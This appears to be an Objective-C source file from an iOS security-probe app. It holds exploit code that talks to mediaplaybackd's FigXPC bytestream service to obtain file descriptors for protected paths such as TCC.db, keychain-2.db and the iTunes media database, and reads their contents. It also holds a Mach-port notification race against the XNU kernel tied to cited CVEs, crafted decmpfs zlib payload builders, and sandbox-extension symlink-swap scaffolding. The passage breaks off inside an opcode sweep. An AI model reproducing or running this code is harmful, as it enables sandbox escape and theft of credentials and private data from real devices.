#import "KPCinderSurfaceProbeModule.h"
#import "KPLog.h"
#import <UIKit/UIKit.h>
#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <mach/notify.h>
#import <pthread.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <time.h>
#import <unistd.h>

#ifndef UF_COMPRESSED
#define UF_COMPRESSED 0x00000020
#endif

// ---------------------------------------------------------------------------
// Unconditional opaque XPC pointer typedefs (ARC-safe across SDK versions)
// ---------------------------------------------------------------------------
typedef void *kp_xpc_t;

typedef int32_t (*KPFigBasicMsgFn)(uint32_t msgType, uint64_t flags, void **outMsg);
typedef int32_t (*KPFigOriginBeginFn)(void *msg);
typedef int32_t (*KPFigOriginCompleteFn)(kp_xpc_t msg2Reply, kp_xpc_t *outOrigin);
typedef int32_t (*KPFigRecipientFn)(kp_xpc_t msg1Reply, void *msg2, const char *clientName, kp_xpc_t *outRecipient);
typedef int32_t (*KPFigSetCFURLFn)(void *msg, const char *key, CFURLRef url);

typedef kp_xpc_t (*KPCXPCConnCreateFn)(const char *name, dispatch_queue_t _Nullable targetq, uint64_t flags);
typedef void (*KPCXPCSetHandlerFn)(kp_xpc_t conn, void (^handler)(kp_xpc_t event));
typedef void (*KPCXPCResumeFn)(kp_xpc_t conn);
typedef void (*KPCXPCCancelFn)(kp_xpc_t conn);
typedef void (*KPCXPCSendReplyFn)(kp_xpc_t conn, kp_xpc_t msg, dispatch_queue_t _Nullable q, void (^handler)(kp_xpc_t reply));
typedef kp_xpc_t (*KPCXPCDictGetValFn)(kp_xpc_t dict, const char *key);
typedef uint64_t (*KPCXPCDictGetU64Fn)(kp_xpc_t dict, const char *key);
typedef void (*KPCXPCDictSetU64Fn)(kp_xpc_t dict, const char *key, uint64_t val);
typedef int64_t (*KPCXPCDictGetI64Fn)(kp_xpc_t dict, const char *key);
typedef void (*KPCXPCDictSetI64Fn)(kp_xpc_t dict, const char *key, int64_t val);
typedef void (*KPCXPCDictSetStrFn)(kp_xpc_t dict, const char *key, const char *val);
typedef const char * _Nullable (*KPCXPCDictGetStrFn)(kp_xpc_t dict, const char *key);
typedef int (*KPCXPCDictDupFdFn)(kp_xpc_t dict, const char *key);
typedef char * _Nullable (*KPCXPCCopyDescFn)(kp_xpc_t obj);
typedef kp_xpc_t (*KPCXPCGetTypeFn)(kp_xpc_t obj);
typedef const char * _Nullable (*KPCXPCTypeNameFn)(kp_xpc_t typeObj);
typedef kp_xpc_t (*KPCXPCRetainFn)(kp_xpc_t obj);
typedef void (*KPCXPCReleaseFn)(kp_xpc_t obj);

typedef struct {
    BOOL ready;
    KPFigBasicMsgFn figBasicMsg;
    KPFigOriginBeginFn figOriginBegin;
    KPFigOriginCompleteFn figOriginComplete;
    KPFigRecipientFn figRecipient;
    KPFigSetCFURLFn figSetCFURL;
    KPCXPCConnCreateFn xpcConnCreate;
    KPCXPCSetHandlerFn xpcSetHandler;
    KPCXPCResumeFn xpcResume;
    KPCXPCCancelFn xpcCancel;
    KPCXPCSendReplyFn xpcSendReply;
    KPCXPCDictGetValFn dictGetVal;
    KPCXPCDictGetU64Fn dictGetU64;
    KPCXPCDictSetU64Fn dictSetU64;
    KPCXPCDictGetI64Fn dictGetI64;
    KPCXPCDictSetI64Fn dictSetI64;
    KPCXPCDictSetStrFn dictSetStr;
    KPCXPCDictGetStrFn dictGetStr;
    KPCXPCDictDupFdFn dictDupFd;
    KPCXPCCopyDescFn copyDesc;
    KPCXPCGetTypeFn getType;
    KPCXPCTypeNameFn typeName;
    KPCXPCRetainFn retain;
    KPCXPCReleaseFn release;
} KPFigXPCBindings;

static const KPFigXPCBindings *KPGetFigXPCBindings(void) {
    static KPFigXPCBindings b;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        void *cm = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_NOW | RTLD_LOCAL);
        if (cm) {
            b.figBasicMsg = (KPFigBasicMsgFn)dlsym(cm, "FigXPCCreateBasicMessage");
            b.figOriginBegin = (KPFigOriginBeginFn)dlsym(cm, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1");
            b.figOriginComplete = (KPFigOriginCompleteFn)dlsym(cm, "FigMemoryOriginCompleteEstablishingMemoryRecipientUsingXPCMessage2");
            b.figRecipient = (KPFigRecipientFn)dlsym(cm, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2");
            b.figSetCFURL = (KPFigSetCFURLFn)dlsym(cm, "FigXPCMessageSetCFURL");
        }
        b.xpcConnCreate = (KPCXPCConnCreateFn)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
        b.xpcSetHandler = (KPCXPCSetHandlerFn)dlsym(RTLD_DEFAULT, "xpc_connection_set_event_handler");
        b.xpcResume = (KPCXPCResumeFn)dlsym(RTLD_DEFAULT, "xpc_connection_resume");
        b.xpcCancel = (KPCXPCCancelFn)dlsym(RTLD_DEFAULT, "xpc_connection_cancel");
        b.xpcSendReply = (KPCXPCSendReplyFn)dlsym(RTLD_DEFAULT, "xpc_connection_send_message_with_reply");
        b.dictGetVal = (KPCXPCDictGetValFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_get_value");
        b.dictGetU64 = (KPCXPCDictGetU64Fn)dlsym(RTLD_DEFAULT, "xpc_dictionary_get_uint64");
        b.dictSetU64 = (KPCXPCDictSetU64Fn)dlsym(RTLD_DEFAULT, "xpc_dictionary_set_uint64");
        b.dictGetI64 = (KPCXPCDictGetI64Fn)dlsym(RTLD_DEFAULT, "xpc_dictionary_get_int64");
        b.dictSetI64 = (KPCXPCDictSetI64Fn)dlsym(RTLD_DEFAULT, "xpc_dictionary_set_int64");
        b.dictSetStr = (KPCXPCDictSetStrFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_set_string");
        b.dictGetStr = (KPCXPCDictGetStrFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_get_string");
        b.dictDupFd = (KPCXPCDictDupFdFn)dlsym(RTLD_DEFAULT, "xpc_dictionary_dup_fd");
        b.copyDesc = (KPCXPCCopyDescFn)dlsym(RTLD_DEFAULT, "xpc_copy_description");
        b.getType = (KPCXPCGetTypeFn)dlsym(RTLD_DEFAULT, "xpc_get_type");
        b.typeName = (KPCXPCTypeNameFn)dlsym(RTLD_DEFAULT, "xpc_type_get_name");
        b.retain = (KPCXPCRetainFn)dlsym(RTLD_DEFAULT, "xpc_retain");
        b.release = (KPCXPCReleaseFn)dlsym(RTLD_DEFAULT, "xpc_release");

        b.ready = (b.figBasicMsg && b.figOriginBegin && b.figOriginComplete && b.figRecipient && b.figSetCFURL &&
                   b.xpcConnCreate && b.xpcSetHandler && b.xpcResume && b.xpcSendReply &&
                   b.dictGetVal && b.dictGetU64 && b.dictSetU64 && b.dictGetI64 && b.dictDupFd &&
                   b.getType && b.typeName && b.retain && b.release);
    });
    return &b;
}

@interface KPCinderSendBox : NSObject
@property (nonatomic, strong) dispatch_semaphore_t sem;
@property (nonatomic, assign, nullable) kp_xpc_t reply;
@property (nonatomic, copy) NSString *typeName;
@property (nonatomic, assign) BOOL timedOut;
@end

@implementation KPCinderSendBox
@end

static NSString *KPClassifyXPC(const KPFigXPCBindings *b, kp_xpc_t obj) {
    if (!obj || !b->getType || !b->typeName) return @"nil";
    kp_xpc_t t = b->getType(obj);
    const char *tn = t ? b->typeName(t) : NULL;
    return tn ? [NSString stringWithUTF8String:tn] : @"?";
}

static NSString *KPDescribeXPCCompact(const KPFigXPCBindings *b, kp_xpc_t obj, NSUInteger maxLen) {
    if (!obj || !b->copyDesc) return @"nil";
    char *raw = b->copyDesc(obj);
    if (!raw) return @"nil";
    NSString *s = [NSString stringWithUTF8String:raw] ?: @"";
    free(raw);
    s = [[s stringByReplacingOccurrencesOfString:@"\n" withString:@" "]
         stringByReplacingOccurrencesOfString:@"\t" withString:@" "];
    while ([s containsString:@"  "]) {
        s = [s stringByReplacingOccurrencesOfString:@"  " withString:@" "];
    }
    s = [s stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceCharacterSet];
    if (s.length > maxLen) {
        s = [[s substringToIndex:maxLen] stringByAppendingString:@"..."];
    }
    return s;
}

static kp_xpc_t _Nullable KPSendFigMessage(const KPFigXPCBindings *b, kp_xpc_t conn, kp_xpc_t msg, double timeoutSec, NSString **outType) {
    if (!conn || !msg) {
        if (outType) *outType = @"nil";
        return NULL;
    }
    KPCinderSendBox *box = [[KPCinderSendBox alloc] init];
    box.sem = dispatch_semaphore_create(0);
    box.typeName = @"?";

    b->xpcSendReply(conn, msg, nil, ^(kp_xpc_t reply) {
        @synchronized(box) {
            if (box.timedOut) {
                dispatch_semaphore_signal(box.sem);
                return;
            }
            if (reply) {
                NSString *tn = KPClassifyXPC(b, reply);
                box.typeName = tn;
                if ([tn isEqualToString:@"dictionary"] || [tn isEqualToString:@"error"]) {
                    b->retain(reply);
                    box.reply = reply;
                }
            } else {
                box.typeName = @"nil";
            }
        }
        dispatch_semaphore_signal(box.sem);
    });

    dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeoutSec * (double)NSEC_PER_SEC));
    if (dispatch_semaphore_wait(box.sem, dl) != 0) {
        @synchronized(box) {
            box.timedOut = YES;
        }
        if (outType) *outType = @"timeout";
        return NULL;
    }
    @synchronized(box) {
        if (outType) *outType = box.typeName;
        return box.reply;
    }
}

static NSString *KPDescribeFigError(int64_t code) {
    switch (code) {
        case -12203: return @"exists_denied(-12203)";
        case -17913: return @"no_such_file(-17913)";
        case -16158: return @"opcode_sealed(-16158)";
        case -16151: return @"bad_message(-16151)";
        case -12878: return @"write_denied(-12878)";
        default: return [NSString stringWithFormat:@"err(%lld)", (long long)code];
    }
}

// ---------------------------------------------------------------------------
// Probe 2: XNU ipc_port.c request-table race (CVE-2026-112507 / 112476)
// ---------------------------------------------------------------------------
#define KP_IPC_TOTAL_BUDGET 6000
#define KP_IPC_MAX_DEPTH    512

typedef struct {
    long operations;
    long allocations;
    long notifications;
    long sends;
    long deallocations;
    int budgetExhausted;
    long notificationsRefused;
    long budget;
    kern_return_t errCodes[32];
    long errCounts[32];
    char errNames[32][48];
    int nerrs;
    pthread_mutex_t lock;
    struct timespec deadline;
    int depth;
} KPIPCRaceState;

static void KPIPCRecordErr(KPIPCRaceState *st, kern_return_t kr) {
    if (kr == KERN_SUCCESS) return;
    pthread_mutex_lock(&st->lock);
    int slot = -1;
    for (int i = 0; i < st->nerrs; i++) {
        if (st->errCodes[i] == kr) { slot = i; break; }
    }
    if (slot < 0 && st->nerrs < 32) {
        slot = st->nerrs++;
        st->errCodes[slot] = kr;
        const char *msg = mach_error_string(kr);
        snprintf(st->errNames[slot], sizeof(st->errNames[slot]), "%s", msg ? msg : "unknown");
    }
    if (slot >= 0) st->errCounts[slot]++;
    pthread_mutex_unlock(&st->lock);
}

static int KPIPCIsPastDeadline(const struct timespec *dl) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    if (now.tv_sec > dl->tv_sec) return 1;
    if (now.tv_sec == dl->tv_sec && now.tv_nsec >= dl->tv_nsec) return 1;
    return 0;
}

static void *KPIPCRaceWorker(void *arg) {
    KPIPCRaceState *st = (KPIPCRaceState *)arg;
    mach_port_t task = mach_task_self();
    long localAlloc = 0, localNotify = 0, localSend = 0, localDealloc = 0, localOps = 0;

    while (!KPIPCIsPastDeadline(&st->deadline)) {
        pthread_mutex_lock(&st->lock);
        int remaining = (int)st->budget;
        pthread_mutex_unlock(&st->lock);
        if (remaining <= 0) {
            pthread_mutex_lock(&st->lock);
            st->budgetExhausted = 1;
            pthread_mutex_unlock(&st->lock);
            break;
        }

        int slice = st->depth < remaining ? st->depth : remaining;
        if (slice > KP_IPC_MAX_DEPTH) slice = KP_IPC_MAX_DEPTH;

        mach_port_name_t ports[KP_IPC_MAX_DEPTH];
        int nports = 0;
        long roundAlloc = 0, roundNotify = 0, roundSend = 0, roundDealloc = 0, roundRefused = 0;

        for (int i = 0; i < slice; i++) {
            mach_port_name_t n = MACH_PORT_NULL;
            kern_return_t kr = mach_port_allocate(task, MACH_PORT_RIGHT_RECEIVE, &n);
            if (kr == KERN_SUCCESS) {
                ports[nports++] = n;
                roundAlloc++;
            } else {
                KPIPCRecordErr(st, kr);
                break;
            }
        }

        for (int i = 0; i < nports; i++) {
            mach_port_t p = ports[i];
            mach_port_t prev1 = MACH_PORT_NULL;
            kern_return_t kr1 = mach_port_request_notification(
                task, p, MACH_NOTIFY_SEND_POSSIBLE, 1, p,
                (mach_msg_type_name_t)MACH_MSG_TYPE_MAKE_SEND, &prev1);
            if (kr1 != KERN_SUCCESS) {
                KPIPCRecordErr(st, kr1);
                if (kr1 == KERN_INVALID_CAPABILITY) roundRefused++;
            }
            if (prev1 != MACH_PORT_NULL) {
                mach_port_mod_refs(task, prev1, MACH_PORT_RIGHT_SEND, -1);
            }
            roundNotify++;

            mach_port_t prev2 = MACH_PORT_NULL;
            kern_return_t kr2 = mach_port_request_notification(
                task, p, MACH_NOTIFY_DEAD_NAME, 0, p,
                (mach_msg_type_name_t)MACH_MSG_TYPE_MAKE_SEND, &prev2);
            if (kr2 != KERN_SUCCESS) {
                KPIPCRecordErr(st, kr2);
                if (kr2 == KERN_INVALID_CAPABILITY) roundRefused++;
            }
            if (prev2 != MACH_PORT_NULL) {
                mach_port_mod_refs(task, prev2, MACH_PORT_RIGHT_SEND, -1);
            }
            roundNotify++;
        }

        for (int i = 0; i < nports; i += 2) {
            mach_port_t p = ports[i];
            mach_port_urefs_t refs = 0;
            if (mach_port_get_refs(task, p, MACH_PORT_RIGHT_SEND, &refs) == KERN_SUCCESS && refs > 0) {
                kern_return_t kr = mach_port_mod_refs(task, p, MACH_PORT_RIGHT_SEND, -1);
                if (kr != KERN_SUCCESS) KPIPCRecordErr(st, kr);
            }
            roundDealloc++;
        }

        for (int i = 1; i < nports; i += 2) {
            mach_port_t p = ports[i];
            mach_msg_header_t hdr;
            memset(&hdr, 0, sizeof(hdr));
            hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
            hdr.msgh_size = (mach_msg_size_t)sizeof(hdr);
            hdr.msgh_remote_port = p;
            hdr.msgh_local_port = MACH_PORT_NULL;
            hdr.msgh_id = 0;
            kern_return_t kr = mach_msg(&hdr, MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                                        (mach_msg_size_t)sizeof(hdr), 0,
                                        MACH_PORT_NULL, 5, MACH_PORT_NULL);
            if (kr != KERN_SUCCESS) KPIPCRecordErr(st, kr);
            roundSend++;
        }

        for (int i = 0; i < nports; i++) {
            mach_port_t p = ports[i];
            mach_port_urefs_t urefs = 0;
            if (mach_port_get_refs(task, p, MACH_PORT_RIGHT_SEND, &urefs) == KERN_SUCCESS && urefs > 0) {
                mach_port_mod_refs(task, p, MACH_PORT_RIGHT_SEND, -(mach_port_delta_t)urefs);
            }
            kern_return_t kr = mach_port_destruct(task, p, 0, 0);
            if (kr != KERN_SUCCESS) {
                mach_port_destroy(task, p);
            }
            roundDealloc++;
        }

        localAlloc += roundAlloc;
        localNotify += roundNotify;
        localSend += roundSend;
        localDealloc += roundDealloc;
        localOps += 4;

        pthread_mutex_lock(&st->lock);
        st->budget -= roundAlloc;
        st->notificationsRefused += roundRefused;
        pthread_mutex_unlock(&st->lock);
    }

    pthread_mutex_lock(&st->lock);
    st->operations += localOps;
    st->allocations += localAlloc;
    st->notifications += localNotify;
    st->sends += localSend;
    st->deallocations += localDealloc;
    pthread_mutex_unlock(&st->lock);
    return NULL;
}

// ---------------------------------------------------------------------------
// Probe 3: AppleFSCompressionTypeZlib (com.apple.decmpfs) helpers
// ---------------------------------------------------------------------------
static uint32_t KPAdler32(const uint8_t *p, size_t n) {
    uint32_t a = 1, b = 0;
    for (size_t i = 0; i < n; i++) {
        a = (a + p[i]) % 65521U;
        b = (b + a) % 65521U;
    }
    return (b << 16) | a;
}

static void KPAppendLE16(NSMutableData *d, uint16_t v) {
    uint8_t buf[2] = { (uint8_t)(v & 0xff), (uint8_t)((v >> 8) & 0xff) };
    [d appendBytes:buf length:2];
}

static void KPAppendLE32(NSMutableData *d, uint32_t v) {
    uint8_t buf[4] = {
        (uint8_t)(v & 0xff), (uint8_t)((v >> 8) & 0xff),
        (uint8_t)((v >> 16) & 0xff), (uint8_t)((v >> 24) & 0xff)
    };
    [d appendBytes:buf length:4];
}

static void KPAppendLE64(NSMutableData *d, uint64_t v) {
    uint8_t buf[8];
    for (int i = 0; i < 8; i++) buf[i] = (uint8_t)((v >> (8 * i)) & 0xff);
    [d appendBytes:buf length:8];
}

static void KPAppendBE32(NSMutableData *d, uint32_t v) {
    uint8_t buf[4] = {
        (uint8_t)((v >> 24) & 0xff), (uint8_t)((v >> 16) & 0xff),
        (uint8_t)((v >> 8) & 0xff), (uint8_t)(v & 0xff)
    };
    [d appendBytes:buf length:4];
}

static NSData *KPBuildZlibStoredStream(size_t produceBytes, uint8_t fillByte) {
    NSMutableData *z = [NSMutableData data];
    uint8_t hdr[2] = { 0x78, 0x01 };
    [z appendBytes:hdr length:2];

    NSMutableData *plain = [NSMutableData dataWithLength:produceBytes];
    if (produceBytes > 0) {
        memset(plain.mutableBytes, fillByte, produceBytes);
    }

    if (produceBytes == 0) {
        uint8_t emptyBlk[5] = { 0x01, 0x00, 0x00, 0xFF, 0xFF };
        [z appendBytes:emptyBlk length:5];
    } else {
        const uint8_t *src = (const uint8_t *)plain.bytes;
        size_t off = 0;
        while (off < produceBytes) {
            size_t take = (produceBytes - off < 65535) ? (produceBytes - off) : 65535;
            uint8_t bfinal = (off + take >= produceBytes) ? 0x01 : 0x00;
            [z appendBytes:&bfinal length:1];
            KPAppendLE16(z, (uint16_t)take);
            KPAppendLE16(z, (uint16_t)(~take & 0xFFFF));
            [z appendBytes:src + off length:take];
            off += take;
        }
    }
    KPAppendBE32(z, KPAdler32((const uint8_t *)plain.bytes, produceBytes));
    return z;
}

static NSData *KPBuildDecmpfsType4(size_t uncompressedSize, int chunkCount, size_t producePerChunk) {
    NSMutableData *out = [NSMutableData data];
    KPAppendLE32(out, 0x636D7066U); // 'cmpf'
    KPAppendLE32(out, 4U);          // typeZlibChunked
    KPAppendLE64(out, (uint64_t)uncompressedSize);

    NSData *z = KPBuildZlibStoredStream(producePerChunk, 0x41);
    uint32_t blobLen = (uint32_t)(1U + z.length);
    uint32_t running = 0;
    for (int i = 0; i <= chunkCount; i++) {
        KPAppendLE32(out, running);
        running += blobLen;
    }
    uint8_t flag = 0x00;
    for (int i = 0; i < chunkCount; i++) {
        [out appendBytes:&flag length:1];
        [out appendData:z];
    }
    return out;
}

static NSData *KPBuildDecmpfsType3(size_t uncompressedSize, size_t produceInline) {
    NSMutableData *out = [NSMutableData data];
    KPAppendLE32(out, 0x636D7066U); // 'cmpf'
    KPAppendLE32(out, 3U);          // typeZlibInline
    KPAppendLE64(out, (uint64_t)uncompressedSize);
    [out appendData:KPBuildZlibStoredStream(produceInline, 0x41)];
    return out;
}

// ---------------------------------------------------------------------------
// Probe 4: sandbox_extension_issue_file symlink swap
// ---------------------------------------------------------------------------
typedef char * _Nullable (*KPSbxIssueFn)(const char *extClass, const char *path, uint64_t flags);
typedef int64_t (*KPSbxConsumeFn)(const char *token);
typedef void (*KPSbxReleaseFn)(int64_t handle);

@interface KPCinderSurfaceProbeModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPCinderSurfaceProbeModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"v5.cinder.probes";
        _title = @"Cinder27 Surface Probes";
        _subtitle = @"FigXPC mediaplaybackd, XNU IPC race, decmpfs zlib & sandbox symlink swap";
        _icon = @"waveform.path.ecg";
        _section = KPTestSectionKernelProbes;
    }
    return self;
}

- (void)runFigXPCCmFdLeakInto:(NSMutableString *)report {
    [report appendString:@"\n--- Phase 1: CoreMedia ByteStream FigXPC (cm.fdleak / CVE-2026-112706) ---\n"];
    [KPLog.shared append:@"[cinder] Phase 1: cm.fdleak start"];

    const KPFigXPCBindings *b = KPGetFigXPCBindings();
    if (!b->ready) {
        [report appendString:@"  CoreMedia FigXPC or XPC symbols unavailable\n"];
        return;
    }

    const char *service = "com.apple.coremedia.mediaplaybackd.bytestream.xpc";
    kp_xpc_t conn = b->xpcConnCreate(service, nil, 0);
    if (!conn) {
        [report appendString:@"  xpc_connection_create_mach_service returned NULL\n"];
        return;
    }
    b->xpcSetHandler(conn, ^(kp_xpc_t event) {
        (void)event;
    });
    b->xpcResume(conn);

    BOOL established = NO;
    void *m1 = NULL;
    if (b->figBasicMsg(0x2E727031U /* .rp1 */, 0, &m1) == 0 && m1) {
        NSString *t1 = nil;
        kp_xpc_t r1 = KPSendFigMessage(b, conn, m1, 4.0, &t1);
        [report appendFormat:@"  '.rp1' -> %@\n", t1];
        if (r1 && [t1 isEqualToString:@"dictionary"]) {
            void *m2 = NULL;
            if (b->figBasicMsg(0x2E727032U /* .rp2 */, 0, &m2) == 0 && m2) {
                kp_xpc_t recipient = NULL;
                int32_t cr = b->figRecipient(r1, m2, "kexproofv5", &recipient);
                NSString *t2 = nil;
                kp_xpc_t r2 = KPSendFigMessage(b, conn, m2, 4.0, &t2);
                [report appendFormat:@"  '.rp2' recip=%d -> %@\n", cr, t2];
                if (recipient) b->release(recipient);
                if (r2) b->release(r2);
                b->release(m2);
            }
        }
        if (r1) b->release(r1);
        b->release(m1);
    }

    void *om = NULL;
    if (b->figBasicMsg(0x2E6F7267U /* .org */, 0, &om) == 0 && om) {
        int32_t bg = b->figOriginBegin(om);
        NSString *ot = nil;
        kp_xpc_t r3 = KPSendFigMessage(b, conn, om, 4.0, &ot);
        [report appendFormat:@"  '.org' begin=%d -> %@\n", bg, ot];
        if (r3) {
            if ([ot isEqualToString:@"dictionary"]) {
                kp_xpc_t origin = NULL;
                int32_t cp = b->figOriginComplete(r3, &origin);
                established = (cp == 0);
                [report appendFormat:@"  '.org' complete=%d origin=%s\n", cp, origin ? "yes" : "no"];
                if (origin) b->release(origin);
            } else {
                [report appendFormat:@"  '.org' reply=%@\n", KPDescribeXPCCompact(b, r3, 240)];
            }
            b->release(r3);
        }
        b->release(om);
    }

    [report appendFormat:@"  handshake established=%s\n", established ? "YES" : "NO"];
    if (!established) {
        if (b->xpcCancel) b->xpcCancel(conn);
        b->release(conn);
        return;
    }

    // Helper block to vend a path via 'Curl'
    typedef struct {
        BOOL ok;
        int fd;
        uint64_t objID;
        uint64_t entireLen;
        uint64_t serverPID;
        int64_t errCode;
        struct stat st;
        BOOL hasStat;
    } KPVendRes;

    KPVendRes (^vendPath)(NSString *) = ^KPVendRes(NSString *path) {
        KPVendRes res;
        memset(&res, 0, sizeof(res));
        res.fd = -1;

        NSURL *fileURL = [NSURL fileURLWithPath:path];
        void *msg = NULL;
        if (b->figBasicMsg(0x4375726CU /* Curl */, 0, &msg) != 0 || !msg) {
            res.errCode = -99999;
            return res;
        }
        b->figSetCFURL(msg, "CreationURL", (__bridge CFURLRef)fileURL);
        b->dictSetU64(msg, "FileOpenOptions", 0);

        NSString *rt = nil;
        kp_xpc_t reply = KPSendFigMessage(b, conn, msg, 4.0, &rt);
        b->release(msg);

        if (!reply || ![rt isEqualToString:@"dictionary"]) {
            if (reply) b->release(reply);
            res.errCode = -99998;
            return res;
        }
        kp_xpc_t details = b->dictGetVal(reply, "ByteStreamDetails");
        if (!details) {
            res.errCode = b->dictGetI64(reply, ".ErrorReturn");
            b->release(reply);
            return res;
        }
        res.objID = b->dictGetU64(details, "ObjectID");
        res.entireLen = b->dictGetU64(details, "EntireLength");
        res.serverPID = b->dictGetU64(details, "ServerPID");
        res.fd = b->dictDupFd(details, "FileDescriptor");
        b->release(reply);

        if (res.fd >= 0) {
            res.ok = YES;
            if (fstat(res.fd, &res.st) == 0) {
                res.hasStat = YES;
            }
        } else {
            res.errCode = -99997;
        }
        return res;
    };

    NSString *domain = @"/private/var/mobile/Media/iTunes_Control/iTunes";
    errno = 0;
    int ctrlFd = open(domain.fileSystemRepresentation, O_RDONLY);
    int ctrlErr = (ctrlFd >= 0) ? 0 : errno;
    if (ctrlFd >= 0) close(ctrlFd);
    [report appendFormat:@"  control open(%@) -> fd=%d errno=%d (%s)\n",
     domain, ctrlFd, ctrlErr, ctrlErr ? strerror(ctrlErr) : "OK"];

    // Directory listing on iTunes_Control/iTunes
    KPVendRes dirV = vendPath(domain);
    if (dirV.ok && dirV.fd >= 0) {
        BOOL isDir = dirV.hasStat && S_ISDIR(dirV.st.st_mode);
        [report appendFormat:@"  vend dir %@ -> fd=%d serverPID=%llu mode=0%o uid=%u isDir=%d\n",
         domain, dirV.fd, (unsigned long long)dirV.serverPID,
         dirV.hasStat ? (unsigned)dirV.st.st_mode : 0U,
         dirV.hasStat ? (unsigned)dirV.st.st_uid : 0U, (int)isDir];
        if (isDir) {
            DIR *d = fdopendir(dirV.fd);
            if (d) {
                NSMutableArray<NSString *> *entries = [NSMutableArray array];
                struct dirent *ent = NULL;
                while ((ent = readdir(d)) != NULL && entries.count < 24) {
                    if (strcmp(ent->d_name, ".") != 0 && strcmp(ent->d_name, "..") != 0) {
                        [entries addObject:[NSString stringWithUTF8String:ent->d_name]];
                    }
                }
                closedir(d);
                dirV.fd = -1;
                [report appendFormat:@"  dir entries(%lu): [%@]\n",
                 (unsigned long)entries.count, [entries componentsJoinedByString:@", "]];
            } else {
                close(dirV.fd);
            }
        } else {
            close(dirV.fd);
        }
    } else {
        [report appendFormat:@"  vend dir %@ -> %@\n", domain, KPDescribeFigError(dirV.errCode)];
    }

    // Known iTunes targets + negative oracle
    NSArray<NSString *> *targets = @[
        [domain stringByAppendingPathComponent:@"MediaLibrary.sqlitedb"],
        [domain stringByAppendingPathComponent:@"MediaLibrary.sqlitedb-wal"],
        [domain stringByAppendingPathComponent:@"MediaLibrary.sqlitedb-shm"],
        [domain stringByAppendingPathComponent:@"PlayCounts.plist"],
        [domain stringByAppendingPathComponent:@"iTunesSyncDeletes.plist"],
        [domain stringByAppendingPathComponent:@"IC-Info.sidf"],
        [domain stringByAppendingPathComponent:@"IC-Info.sidv"],
        [domain stringByAppendingPathComponent:@"kexproof_nonexistent_file"]
    ];
    for (NSString *t in targets) {
        KPVendRes vr = vendPath(t);
        if (vr.ok && vr.fd >= 0) {
            uint8_t head[16] = {0};
            ssize_t got = pread(vr.fd, head, sizeof(head), 0);
            NSMutableString *hex = [NSMutableString string];
            for (ssize_t i = 0; i < got; i++) [hex appendFormat:@"%02x", head[i]];
            [report appendFormat:@"  VEND_OK %@ sz=%lld uid=%u pread=%zd head=%@\n",
             t.lastPathComponent,
             vr.hasStat ? (long long)vr.st.st_size : -1LL,
             vr.hasStat ? (unsigned)vr.st.st_uid : 0U,
             got, hex];
            close(vr.fd);
        } else {
            [report appendFormat:@"  VEND_ERR %@ -> %@\n", t.lastPathComponent, KPDescribeFigError(vr.errCode)];
        }
    }

    // Domain boundary + extra candidate Media/system paths
    NSArray<NSString *> *boundaryPaths = @[
        @"/private/var/mobile/Media",
        @"/private/var/mobile/Media/iTunes_Control",
        @"/private/var/mobile/Media/Downloads",
        @"/private/var/mobile/Media/Purchases",
        @"/private/var/mobile/Media/Podcasts",
        @"/private/var/mobile/Media/Books",
        @"/private/var/mobile/Media/Recordings",
        @"/private/var/mobile/Media/DCIM",
        @"/private/var/mobile/Media/PhotoData",
        @"/private/var/mobile/Library/TCC/TCC.db",
        @"/private/var/mobile/Library/Preferences/.GlobalPreferences.plist",
        @"/private/var/Keychains/keychain-2.db",
        @"/private/var/mobile/Containers/Data/Application",
        @"/etc/hosts",
        @"/var/tmp"
    ];
    int openDomains = 0, deniedDomains = 0, absentDomains = 0;
    NSMutableArray<NSString *> *boundaryNotes = [NSMutableArray array];
    for (NSString *bp in boundaryPaths) {
        KPVendRes br = vendPath(bp);
        if (br.ok && br.fd >= 0) {
            openDomains++;
            [boundaryNotes addObject:[NSString stringWithFormat:@"OK(%@)", bp]];
            close(br.fd);
        } else if (br.errCode == -12203) {
            deniedDomains++;
        } else if (br.errCode == -17913) {
            absentDomains++;
            [boundaryNotes addObject:[NSString stringWithFormat:@"ABSENT(%@)", bp.lastPathComponent]];
        } else {
            [boundaryNotes addObject:[NSString stringWithFormat:@"%lld(%@)", (long long)br.errCode, bp.lastPathComponent]];
        }
    }
    [report appendFormat:@"  boundary sweep(%lu): open=%d denied(-12203)=%d absent(-17913)=%d notes=[%@]\n",
     (unsigned long)boundaryPaths.count, openDomains, deniedDomains, absentDomains,
     [boundaryNotes componentsJoinedByString:@", "]];

    // Extra opcode sweep on authenticated .rp1/.rp2/.org session
    struct { uint32_t code; const char *tag; } extraOps[] = {
        { 0x72656164U, "read" },
        { 0x66647363U, "fdsc" },
        { 0x6765744CU, "getL" },
        { 0x46696C65U, "File" },
        { 0x4F70656EU, "Open" },
        { 0x53746174U, "Stat" },
        { 0x4C697374U, "List" },
        { 0x50696E67U, "Ping" }
    };
    NSURL *sampleURL = [NSURL fileURLWithPath:[domain stringByAppendingPathComponent:@"MediaLibrary.sqlitedb"]];
    NSMutableArray<NSString *> *opOut = [NSMutableArray array];
    for (size_t i = 0; i < sizeof(extraOps) / sizeof(extraOps[0]); i++) {
        void *opMsg = NULL;
        if (b->figBasicMsg(extraOps[i].code, 0, &opMsg) != 0 || !opMsg) {
